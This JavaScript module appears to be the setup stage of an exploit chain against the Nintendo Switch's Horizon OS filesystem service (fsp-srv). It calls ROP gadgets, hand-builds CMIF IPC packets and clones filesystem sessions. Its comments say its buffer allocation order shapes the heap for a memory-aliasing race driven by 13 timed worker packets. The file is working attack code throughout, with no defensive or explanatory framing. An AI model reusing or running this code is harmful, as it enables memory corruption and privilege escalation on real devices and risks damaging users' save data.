import coreRuntime from "../runtime.mjs";
import {validateGuardPlan} from "../config.mjs";
import {isVerboseLogging, verboseLog} from "../logger.mjs";
import {formatOpenFootprint} from "../log-format.mjs";

const {
    F_Tick,
    GADGET_MEMCPY,
    GADGET_MEMSET,
    allocPage,
    allocWorkerResources,
    applyCmifContext,
    borrowThreadScheduling,
    buildWaveFrames,
    findSvcSetCoreMask,
    call_rop,
    cloneFsSession,
    cloneObject,
    cmifReply,
    createGateBlock,
    findLastSendIndex,
    findSendForPacket,
    getMountHandle,
    hex32,
    ipcCommit,
    ipcCommitChecked,
    ipcCreateDirectory,
    ipcCreateFile,
    ipcFreeSpace,
    ipcGetEntryType,
    ipcDeleteDirectoryRecursivelyChecked,
    normalizedPath,
    openContentStorage,
    openFspSession,
    prepPacket,
    prepareIpcStorageReadPacket,
    readAllocationCounters,
    removeScratchTree,
    sendIPC,
    write32,
    write8,
    writeStr,
    writeXDesc
} = coreRuntime;

// ----- Setup steps (S1 to S10) -----

/**
 * S1: take control of how the raw threads the exploit already owns get
 * scheduled. The worker priorities need 13 contiguous slots under Horizon's limit.
 */
export async function borrowRawThreadScheduling() {
    const rawScheduling = borrowThreadScheduling();

    if (!rawScheduling) {
        return failedStep("raw-thread-scheduling-unavailable");
    }

    /*
     * Worker priorities form one contiguous range from this base. Check that the
     * whole range fits under Horizon's priority limit before any worker starts.
     */
    if (findSvcSetCoreMask() === 0n) {
        return failedStep("svc-set-core-mask-not-found");
    }

    if (rawScheduling.priority + 12 > 63) {
        return failedStep("priority-range-too-narrow",
                          "base=" + rawScheduling.priority + "; need=13");
    }

    return {ok: true, rawScheduling};
}

/**
 * S2: open the fsp-srv root session plus two clones of the save filesystem. The
 * root session is the one promoted later. A failed clone here leaves the attempt
 * with no save to work in.
 */
export async function openFspSessions({helpers}) {
    const handles = {
        auxiliaryStorageHandle: 0,
        candidateHandle: 0,
        extentTriggerHandle: 0,
        extraStorages: [],
        pinHandle: 0,
        rootClones: [],
        saveClones: [],
        storageHandle: 0,
        triggerHandle: 0
    };

    const rootSession = openFspSession();

    if (!rootSession) {
        return failedStep("fsp-session-open-failed");
    }

    const pktBuf = allocPage(0x2000);
    let savedHandle;
    let temporaryHandle;
    const cleanupHandles = () => helpers.cleanup({
        ...handles, rootSession, savedHandle, temporaryHandle
    });

    /*
     * MC has no "save" mount — the writable user content lives under "user0"
     * (verified live on this console by the foundation probe). The name is
     * overridable for benches via globalThis.__CIVSWITCHFS_MOUNT__, same hook
     * regime.mjs reads.
     */
    const saveMount = getMountHandle(globalThis.__CIVSWITCHFS_MOUNT__ || "user0");

    if (!saveMount) {
        cleanupHandles();
        return failedStep("save-mount-unavailable");
    }

    savedHandle = cloneObject(saveMount.handle, saveMount.objId);

    if (!savedHandle) {
        cleanupHandles();
        return failedStep("save-filesystem-clone-failed");
    }

    temporaryHandle = cloneObject(saveMount.handle, saveMount.objId);

    if (!temporaryHandle) {
        cleanupHandles();
        return failedStep("temporary-filesystem-clone-failed");
    }

    return {ok: true, pktBuf, handles: {
        ...handles, rootSession, savedHandle, temporaryHandle
    }};
}

/**
 * S3: create the /hole scratch tree, the dirty file and the canary chain. Every
 * command is guarded, because a half-built /hole is worse than a missing one:
 * each failure removes the tree before it returns.
 */
export async function createScratchTree({
    config,
    helpers,
    handleResources,
    savedHandle,
    temporaryHandle
}) {
    const cleanupHandles = () => helpers.cleanup({
        ...handleResources,
        savedHandle, temporaryHandle
    });
    const failScratch = failure => {
        removeScratchTree(savedHandle, SCRATCH_DIR);
        cleanupHandles();
        return failure;
    };

    const SCRATCH_DIR = "/hole";
    const dirtyFilePath = SCRATCH_DIR + "/commit_data";
    const canaryPath = normalizedPath(SCRATCH_DIR + "/canary", config.CANARY_LENGTH);
    const selectedDir = SCRATCH_DIR + "/selected";
    const segmentSalt = Number(call_rop(F_Tick) & 0x1FFFFFFFFFFFn).toString(10);
    const segments = ["S0_" + segmentSalt, "S1_" + segmentSalt, "S2_" + segmentSalt];
    const markerPath = SCRATCH_DIR + "/" + segments[0] + "/" + segments[1] + "/" + segments[2] + "/SPAN_MARKER";

    const scratchRecovery = recoverStaleScratchTree(savedHandle, SCRATCH_DIR);

    if (!scratchRecovery.ok) {
        return failScratch(failedStep(scratchRecovery.failureReason,
                                      scratchRecovery.failureDetail));
    }

    if (scratchRecovery.removed) {
        await log("Removed stale /hole from the previous run and verified the commit.");
    }

    const freeSpace = ipcFreeSpace(savedHandle, "/");
    const requiredBytes = config.DIRTY_FILE_SIZE + 0x500000;

    if (freeSpace.error !== 0 || freeSpace.bytes <= requiredBytes) {
        return failScratch(failedStep("insufficient-save-free-space",
                                      "result=" + hex32(freeSpace.error) + "; bytes=" +
            freeSpace.bytes + "; requiredMoreThan=" + requiredBytes));
    }

    const scratchRootFailure = createScratchRoot(savedHandle, SCRATCH_DIR);

    if (scratchRootFailure) {
        return failScratch(scratchRootFailure);
    }

    const dirtyFileResult = ipcCreateFile(savedHandle, dirtyFilePath,
                                          config.DIRTY_FILE_SIZE);

    if (dirtyFileResult !== 0) {
        return failScratch(failedStep("dirty-file-create-failed",
                                      "result=" + hex32(dirtyFileResult)));
    }

    const canaryFailure = createCanaryChain(savedHandle, canaryPath);

    if (canaryFailure) {
        return failScratch(canaryFailure);
    }

    const abortControl = sendAbortControl(savedHandle);

    if (!abortControl.ok) {
        return failScratch(abortControl);
    }

    const selectedDirectoryResult = ipcCreateDirectory(savedHandle, selectedDir);

    if (selectedDirectoryResult !== 0) {
        return failScratch(failedStep("selected-directory-create-failed",
                                      "result=" + hex32(selectedDirectoryResult)));
    }

    const spanFailure = createSpanTree(temporaryHandle, SCRATCH_DIR, segments, markerPath);

    if (spanFailure) {
        return failScratch(spanFailure);
    }

    const scratchTreeCommitFailure = commitScratchTree(savedHandle);

    if (scratchTreeCommitFailure) {
        return failScratch(scratchTreeCommitFailure);
    }

    return {ok: true, SCRATCH_DIR, abortControlCanonical: abortControl.abortControlCanonical,
        canaryPath, dirtyFilePath, segments, selectedDir,
        setupPath: abortControl.setupPath, setupPkt: abortControl.setupPkt};
}

/**
 * Remove a stale scratch directory before an attempt, returning success only after
 * the deletion is committed and a follow-up lookup confirms absence.
 */
export function recoverStaleScratchTree(savedHandle, scratchDir) {
    const initial = ipcGetEntryType(savedHandle, scratchDir);

    if (initial.error === 0x202) {
        return {ok: true, removed: false};
    }

    if (initial.error !== 0) {
        return {ok: false, removed: false, failureReason: "scratch-path-check-failed",
            failureDetail: "result=" + hex32(initial.error)};
    }

    if (initial.type !== 0) {
        return {ok: false, removed: false, failureReason: "scratch-path-is-not-a-directory",
            failureDetail: "type=" + initial.type};
    }

    const deletion = ipcDeleteDirectoryRecursivelyChecked(savedHandle, scratchDir);

    if (deletion.transport !== 0 || deletion.result !== 0) {
        return {ok: false, removed: false, failureReason: "stale-scratch-delete-failed",
            failureDetail: "transport=" + hex32(deletion.transport) +
                "; result=" + hex32(deletion.result)};
    }

    const commit = ipcCommitChecked(savedHandle);

    if (commit.transport !== 0 || commit.result !== 0) {
        return {ok: false, removed: false, failureReason: "stale-scratch-commit-failed",
            failureDetail: "transport=" + hex32(commit.transport) +
                "; result=" + hex32(commit.result)};
    }

    const verification = ipcGetEntryType(savedHandle, scratchDir);

    if (verification.error !== 0x202) {
        return {ok: false, removed: false, failureReason: "stale-scratch-absence-unverified",
            failureDetail: "result=" + hex32(verification.error)};
    }

    return {ok: true, removed: true};
}

/** Create /hole on the save and commit it, so the tree exists on the media before the dirty writes start. */
function createScratchRoot(savedHandle, SCRATCH_DIR) {
    const createResult = ipcCreateDirectory(savedHandle, SCRATCH_DIR);
    let commitResult = null;

    if (createResult === 0) {
        commitResult = ipcCommit(savedHandle);
    }

    if (createResult === 0 && commitResult === 0) {
        return null;
    }

    let commitDetail = "not-run";

    if (commitResult !== null) {
        commitDetail = hex32(commitResult);
    }

    return failedStep("scratch-root-create-or-commit-failed",
                      "create=" + hex32(createResult) + "; commit=" + commitDetail);
}

/** Create the canary path one directory at a time, then the file at the end of it. */
function createCanaryChain(savedHandle, canaryPath) {
    const canaryParts = canaryPath.slice(1).split("/");
    let directories = 0;
    let mkdirFailure = null;

    for (let i = 2; i < canaryParts.length; i++) {
        const result = ipcCreateDirectory(savedHandle, "/" + canaryParts.slice(0, i).join("/"));

        /*
         * 0x402 means the directory is already there. An earlier attempt can
         * leave part of the chain behind, and that is no failure.
         */
        if (result !== 0 && (result & 0x3FFFFF) !== 0x402) {
            mkdirFailure = {index: i, pathLength: canaryParts
                .slice(0, i).join("/").length + 1, result};
            break;
        }

        directories++;
    }

    const createResult = mkdirFailure
        ? 0xFFFFFFFF
        : ipcCreateFile(savedHandle, canaryPath, 1);

    if (!mkdirFailure && createResult === 0) {
        return null;
    }

    let failureDetail = "pathLen=" + canaryPath.length + "; dirs=" +
        directories + "/" + (canaryParts.length - 2);

    if (mkdirFailure) {
        failureDetail += "; mkdirAt=" + mkdirFailure.index +
            "; mkdirLen=" + mkdirFailure.pathLength +
            "; mkdirResult=" + hex32(mkdirFailure.result);
    }

    return failedStep("canary-chain-create-failed",
                      failureDetail + "; create=" + hex32(createResult));
}

/**
 * Send one request with an empty path. Its canonical result becomes the
 * reference the copy waves compare their own replies against.
 */
function sendAbortControl(savedHandle) {
    const setupPkt = allocPage(0x2000);
    const setupPath = allocPage(0x1000);

    write8(setupPath, 0n);
    prepPacket(setupPkt, (4 | (1 << 16)) >>> 0, 8, []);
    writeXDesc(setupPkt, 8, setupPath, 1);
    write32(setupPkt + 0x10n, 0x49434653n);
    write32(setupPkt + 0x18n, 7n);

    const abortTransport = Number(sendIPC(savedHandle, setupPkt)) >>> 0;

    if (abortTransport !== 0) {
        return failedStep("abort-control-transport-failed",
                          "transport=" + hex32(abortTransport));
    }

    return {
        ok: true,
        abortControlCanonical: cmifReply(setupPkt).result & 0x3FFFFF,
        setupPath,
        setupPkt
    };
}

/** Build the nested S0/S1/S2 chain on the temporary save, then drop the marker inside it. */
function createSpanTree(temporaryHandle, SCRATCH_DIR, segments, markerPath) {
    let running = SCRATCH_DIR;

    for (let i = 0; i < segments.length; i++) {
        running += "/" + segments[i];
        const spanDirectoryResult = ipcCreateDirectory(temporaryHandle, running);

        if (spanDirectoryResult !== 0) {
            return failedStep("span-directory-create-failed",
                              "index=" + i + "; result=" + hex32(spanDirectoryResult));
        }
    }

    const spanMarkerResult = ipcCreateFile(temporaryHandle, markerPath, 1);

    if (spanMarkerResult !== 0) {
        return failedStep("span-marker-create-failed",
                          "result=" + hex32(spanMarkerResult));
    }

    return null;
}

/*
 * Commit the scratch-tree metadata before any wave adds its DIRTY_FILE_SIZE
 * bytes. Left dirty, that metadata can push the BC save past its roughly 8 MiB
 * outstanding-dirty cap, which poisons the filesystem session.
 */
function commitScratchTree(savedHandle) {
    const commitResult = ipcCommit(savedHandle);

    if (commitResult !== 0) {
        return failedStep("scratch-tree-commit-failed",
                          "result=" + hex32(commitResult));
    }

    return null;
}

/**
 * S4: open the primary IStorage and its clones. Six save clones and four root
 * clones fill the worker slots, so the wave layout fixes the count.
 *
 * `extraSaveClones` adds one save clone per guard the dose borrows from a path slot. The path
 * slots send on root clones, and a rename issued there acts on the wrong mount: the request is
 * rejected before it reaches the save directory.
 */
export async function openStorageAndClones({
    helpers,
    handleResources,
    SCRATCH_DIR,
    pktBuf,
    rootSession,
    savedHandle,
    extraSaveClones = 0
}) {
    const saveClones = [];
    const rootClones = [];

    /*
     * Counter 3 steps by whole pages, so a content storage that needs a fresh 0x600 slab
     * shows up here as a page-sized step. This is the first of the four opens, and the one
     * the copy phase inherits its slab layout from. The counters cost two extra IPC calls,
     * so the trace stays off outside a verbose run.
     */
    const traceOpen = isVerboseLogging();
    const countersBefore = traceOpen ? readAllocationCounters(rootSession, pktBuf) : null;
    const storageHandle = openContentStorage(rootSession);
    const countersAfter = traceOpen ? readAllocationCounters(rootSession, pktBuf) : null;

    if (isVerboseLogging()) {
        await verboseLog("OPEN: label=storage" + formatOpenFootprint(countersBefore, countersAfter));
    }

    const cleanupHandles = () => helpers.cleanup({
        ...handleResources,
        storageHandle, saveClones, rootClones
    });

    if (!storageHandle) {
        removeScratchTree(savedHandle, SCRATCH_DIR);
        cleanupHandles();
        return failedStep("primary-storage-open-failed");
    }

    const saveCloneCount = 6 + Math.max(0, Number(extraSaveClones) | 0);

    for (let i = 0; i < saveCloneCount; i++) {
        const handle = cloneFsSession(savedHandle);

        if (!handle) {
            removeScratchTree(savedHandle, SCRATCH_DIR);
            cleanupHandles();
            return failedStep("save-filesystem-clone-failed",
                              "index=" + i);
        }

        saveClones.push(handle);
    }
    for (let i = 0; i < 4; i++) {
        const handle = cloneFsSession(rootSession);

        if (!handle) {
            removeScratchTree(savedHandle, SCRATCH_DIR);
            cleanupHandles();
            return failedStep("root-filesystem-clone-failed",
                              "index=" + i);
        }

        rootClones.push(handle);
    }

    return {ok: true, rootClones, saveClones, storageHandle};
}

/** S5: clone the two handles the trigger packets send through. */
export async function openTriggerHandles({
    helpers,
    handleResources,
    SCRATCH_DIR,
    savedHandle,
    temporaryHandle
}) {
    const triggerHandle = cloneFsSession(savedHandle);
    const extentTriggerHandle = cloneFsSession(temporaryHandle);
    const cleanupHandles = () => helpers.cleanup({
        ...handleResources,
        triggerHandle, extentTriggerHandle
    });

    if (!triggerHandle || !extentTriggerHandle) {
        removeScratchTree(savedHandle, SCRATCH_DIR);
        cleanupHandles();
        return failedStep("trigger-handle-clone-failed",
                          "trigger=" + Boolean(triggerHandle) + "; extent=" +
            Boolean(extentTriggerHandle));
    }

    return {ok: true, extentTriggerHandle, triggerHandle};
}

/**
 * S6: allocate the packet and path buffers. Their allocation order is part of
 * the heap layout the alias depends on, so never sort them or batch them together.
 */
export function allocatePacketBuffers({
    SCRATCH_DIR,
    canaryPath
}) {
    const triggerBuf = allocPage(0x2000);
    const fragmentBufs = [];

    for (let i = 0; i < 4; i++) {
        fragmentBufs.push(allocPage(0x2000));
    }

    const canaryBufMem = allocPage(0x1000);
    writeStr(canaryBufMem, canaryPath);

    const guardPath = normalizedPath(SCRATCH_DIR + "/absent", 0x300);
    const guardPathC = guardPath.slice(0, -1) + "C";
    const guardBuf0 = allocPage(0x1000);
    const guardBuf1 = allocPage(0x1000);
    writeStr(guardBuf0, guardPath);
    writeStr(guardBuf1, guardPathC);

    const fillerSrc = "/NS2_SRC00000000";
    const fillerDst = normalizedPath(SCRATCH_DIR + "/page_absent", 0x7EF);
    const fillerBuf0 = allocPage(0x1000);
    const fillerBuf1 = allocPage(0x1000);
    writeStr(fillerBuf0, fillerSrc);
    writeStr(fillerBuf1, fillerDst);

    return {ok: true, canaryBufMem, fillerBuf0, fillerBuf1,
        fillerDst, fillerSrc, fragmentBufs, guardBuf0, guardBuf1, guardPath,
        guardPathC, triggerBuf};
}

/**
 * S7: build the 13 role packets. A packet's index in `REQ` is its worker slot,
 * so each one is written in place instead of through a loop.
 */
export function buildIpcRequests({
    config,
    canaryBufMem,
    canaryPath,
    fillerBuf0,
    fillerBuf1,
    fragmentBufs,
    guardBuf0,
    guardBuf1,
    triggerBuf
}) {
    const REQ = [];

    /*
     * The guard list is a config claim, so it is checked before a single packet is written:
     * a guard outside the rename slots would lose its own packet, and a delay list of the
     * wrong length would leave a guard with no sleep to wait on.
     */
    const guardPlan = validateGuardPlan({
        guardRoles: config.GUARD_ROLES,
        guardDelays: config.guardDelays,
        workerRoles: config.workerRoles,
        candidateReadInWave: config.CANDIDATE_READ_IN_WAVE,
        candidateReadRole: config.CANDIDATE_READ_ROLE,
        fragmentRoles: config.FRAGMENT_ROLES
    });

    if (!guardPlan.ok) {
        return {ok: false, error: guardPlan.error};
    }

    const guardRoles = config.GUARD_ROLES;

    for (let i = 0; i < 13; i++) {
        REQ.push(allocPage(0x2000));
    }

    // Role 0: Commit (cmd 10)
    prepPacket(REQ[0], 4, 8, [[16, 0x49434653], [24, 10]]);

    // W1's IStorage::Read receives WAVE_READ_SIZE bytes through this B descriptor.
    const bottleneckRecv = allocPage(config.WAVE_READ_SIZE + 0x2000);
    prepareIpcStorageReadPacket(REQ[1], 0, config.WAVE_READ_SIZE, bottleneckRecv);

    // Roles 2-5: fragment cmd 1002
    for (let i = 0; i < 4; i++) {
        prepPacket(REQ[2 + i], (4 | (1 << 16)) >>> 0, 8,
                   [[16, 0x49434653], [24, 1002]]);
        writeXDesc(REQ[2 + i], 8, fragmentBufs[i], config.SLOT_SIZE);
    }

    // Role 6: canary GetEntryType (cmd 7)
    prepPacket(REQ[6], (4 | (1 << 16)) >>> 0, 8, [[16, 0x49434653], [24, 7]]);
    writeXDesc(REQ[6], 8, canaryBufMem, canaryPath.length + 1);

    /*
     * Rename slots. A guard carries two 0x300-byte paths, so the module allocates one class-42
     * buffer per path and the role holds two 0x330 chunks for the length of its handler: that
     * is the dose. A filler carries a short source and a 0x7F0 destination, which lands in
     * class 0x800 and leaves the class-42 slab alone. GUARD_ROLES decides which slot gets
     * which; the validation above already proved the list is inside these slots.
     */
    for (let idx = 7; idx <= 8; idx++) {
        if (guardRoles.indexOf(idx) >= 0) {
            continue;
        }

        prepPacket(REQ[idx], (4 | (2 << 16)) >>> 0, 8,
                   [[32, 0x49434653], [40, 5]]);
        writeXDesc(REQ[idx], 8, fillerBuf0, 16);
        writeXDesc(REQ[idx], 16, fillerBuf1, 0x7F0, 1);
    }

    /*
     * The candidate-read slot keeps its filler packet unless the in-wave read is armed, in
     * which case it carries an IStorage::Read on the candidate instead. Only the packet
     * changes here: the response buffer is allocated now, before any wave, so the send only
     * has to patch the handle and the array allocation happens at the read, inside the wave.
     */
    let candidateReadBuf = 0;

    if (config.CANDIDATE_READ_IN_WAVE === true) {
        candidateReadBuf = allocPage(0x1000);
        call_rop(GADGET_MEMSET, candidateReadBuf, 0xA5n, BigInt(config.CANDIDATE_READ_BYTES));
        prepareIpcStorageReadPacket(REQ[config.CANDIDATE_READ_ROLE], 0,
                                    config.CANDIDATE_READ_BYTES, candidateReadBuf);
    }

    // Role 9 support packets: pin, clear, pre-release
    const pinPkt = allocPage(0x2000);
    const clearPkt = allocPage(0x2000);
    const prePkt = allocPage(0x2000);
    prepPacket(pinPkt, 4, 8, [[16, 0x49434653], [24, 200]]);
    write32(pinPkt, 6n); write32(pinPkt + 20n, 1n); write32(pinPkt + 28n, 9n);
    prepPacket(clearPkt, 4, 8, [[16, 0x49434653], [24, 1009]]);
    write32(clearPkt, 6n); write32(clearPkt + 20n, 1n); write32(clearPkt + 28n, 9n);
    prepPacket(prePkt, 4, 8, [[16, 0x49434653], [24, 1009]]);
    write32(prePkt, 6n); write32(prePkt + 20n, 1n); write32(prePkt + 28n, 9n);

    // Role 9: CloseObject
    prepPacket(REQ[9], 4, 8, []);
    write8(REQ[9] + 16n, 2n);
    write32(REQ[9] + 20n, 0n);
    write32(REQ[9] + 28n, 0n);

    // Guard RenameFile (cmd 5): every role in the dose, in list order.
    for (const role of guardRoles) {
        prepPacket(REQ[role], (4 | (2 << 16)) >>> 0, 8,
                   [[32, 0x49434653], [40, 5]]);
        writeXDesc(REQ[role], 8, guardBuf0, 0x301);
        writeXDesc(REQ[role], 16, guardBuf1, 0x301, 1);
    }

    // Role 12: trigger GetEntryType (cmd 7)
    prepPacket(REQ[12], (4 | (1 << 16)) >>> 0, 8,
               [[16, 0x49434653], [24, 7]]);
    writeXDesc(REQ[12], 8, triggerBuf, config.SLOT_SIZE);

    return {ok: true, REQ, candidateReadBuf, clearPkt, pinPkt, prePkt};
}

/**
 * S8: prove that the filler and guard path pairs resolve as absent, then open
 * the auxiliary storage the alias copy uses.
 */
export async function checkPathPair({
    config,
    helpers,
    handleResources,
    SCRATCH_DIR,
    fillerDst,
    fillerSrc,
    guardPath,
    guardPathC,
    pktBuf,
    rootSession,
    savedHandle
}) {
    let auxiliaryStorageHandle;
    const cleanupHandles = () => helpers.cleanup({
        ...handleResources,
        auxiliaryStorageHandle
    });

    const fillersActive = config.workerRoles.includes(7) ||
        config.workerRoles.includes(8);
    let fillerControlOk = true;

    if (fillersActive) {
        const fillerControl = await helpers.checkPathPairQuiet(fillerSrc, 16, fillerDst, 0x7F0,
                                                               {savedHandle, returnDiagnostics: true});
        fillerControlOk = fillerControl.ok;
    }

    let guardControl = null;

    if (fillerControlOk) {
        guardControl = await helpers.checkPathPairQuiet(guardPath, 0x301, guardPathC, 0x301,
                                                        {savedHandle, returnDiagnostics: true});
    }

    let guardControlOk = null;

    if (guardControl) {
        guardControlOk = guardControl.ok;
    }

    const controlOk = Boolean(fillerControlOk && guardControlOk);

    if (!controlOk) {
        removeScratchTree(savedHandle, SCRATCH_DIR);
        cleanupHandles();
        let guardControlDetail = "not-run";

        if (guardControlOk !== null) {
            guardControlDetail = String(Boolean(guardControlOk));
        }

        return failedStep("path-pair-control-failed",
                          "filler=" + Boolean(fillerControlOk) + "; guard=" +
            guardControlDetail);
    }

    const traceAuxiliary = isVerboseLogging();
    const auxiliaryBefore = traceAuxiliary ? readAllocationCounters(rootSession, pktBuf) : null;
    auxiliaryStorageHandle = openContentStorage(rootSession);
    const auxiliaryAfter = traceAuxiliary ? readAllocationCounters(rootSession, pktBuf) : null;

    if (isVerboseLogging()) {
        await verboseLog("OPEN: label=auxiliary" + formatOpenFootprint(auxiliaryBefore, auxiliaryAfter));
    }


    if (!auxiliaryStorageHandle) {
        removeScratchTree(savedHandle, SCRATCH_DIR);
        cleanupHandles();
        return failedStep("auxiliary-storage-open-failed");
    }

    return {ok: true, auxiliaryStorageHandle};
}

/**
 * S9: stamp every packet with the CMIF context id its service expects. Role 9
 * carries no object, so it stays untouched.
 */
export function applyCmifContexts({
    REQ,
    clearPkt,
    pinPkt,
    prePkt
}) {
    for (let roleIndex = 0; roleIndex < 13; roleIndex++) {
        let contextId = 9;

        if (roleIndex === 0 || (roleIndex >= 2 && roleIndex <= 5)) {
            contextId = 3;
        }

        if (roleIndex !== 9) {
            applyCmifContext(REQ[roleIndex], contextId);
        }
    }
    applyCmifContext(pinPkt, 9);
    applyCmifContext(clearPkt, 9);
    applyCmifContext(prePkt, 9);

    return {ok: true};
}

/**
 * S10: build the plans, gates and packet backups the wave orchestrator sends. A
 * sent worker mutates its own frame, so pin, clear and pre each keep a pristine
 * copy to restore from before the next wave.
 */
export async function prepareWaveInfrastructure({
    helpers,
    REQ,
    clearPkt,
    pinPkt,
    prePkt,
    rootClones,
    saveClones,
    storageHandle,
    triggerBuf,
    triggerHandle,
    config,
    rootSession
}) {
    const roleHandles = [
        saveClones[0], storageHandle, rootClones[0], rootClones[1],
        rootClones[2], rootClones[3], saveClones[1], saveClones[2],
        saveClones[3], 0, saveClones[4], saveClones[5], triggerHandle
    ];

    /*
     * A path slot lent to the dose sends its rename on a save clone instead of its root clone.
     * The clones come after the six the wave already uses, in dose order, so the mapping is
     * stable whatever the slot is.
     */
    let borrowClone = 6;

    for (const role of config.GUARD_ROLES || []) {
        if (role < 2 || role > 5) {
            continue;
        }

        roleHandles[role] = saveClones[borrowClone] || 0;
        borrowClone++;
    }

    const gates = createGateBlock();

    const plans = helpers.buildPlans({config: config, REQ, clearPkt,
        gates, pinPkt, prePkt, roleHandles,
        rootSession: rootSession, triggerBuf});
    const sendIndices = plans.map(findLastSendIndex);
    const pinSendIndex = findSendForPacket(plans[9], pinPkt);
    const clearSendIndex = findSendForPacket(plans[9], clearPkt);
    const preSendIndex = findSendForPacket(plans[9], prePkt);

    const waveData = buildWaveFrames(plans, REQ, triggerBuf, sendIndices);

    const workerResources = allocWorkerResources(13);

    const pinBk = allocPage(0x2000);
    call_rop(GADGET_MEMCPY, pinBk, pinPkt, 0x1000n);
    const clearBk = allocPage(0x2000);
    call_rop(GADGET_MEMCPY, clearBk, clearPkt, 0x1000n);
    const preBk = allocPage(0x2000);
    call_rop(GADGET_MEMCPY, preBk, prePkt, 0x1000n);

    const waveExtra = {
        packets: [
            { pkt: pinPkt, backup: pinBk },
            { pkt: clearPkt, backup: clearBk },
            { pkt: prePkt, backup: preBk }
        ],
        triggerBuf: triggerBuf,
        triggerFirstByte: 0x2F
    };

    return {ok: true, clearSendIndex, gates, pinSendIndex, preSendIndex, roleHandles, sendIndices, waveData, waveExtra, workerResources};
}

/** Failure shape shared by the setup steps: a reason code plus optional detail. */
function failedStep(failureReason, failureDetail) {
    const result = {ok: false, failureReason};

    if (failureDetail) {
        result.failureDetail = failureDetail;
    }

    return result;
}
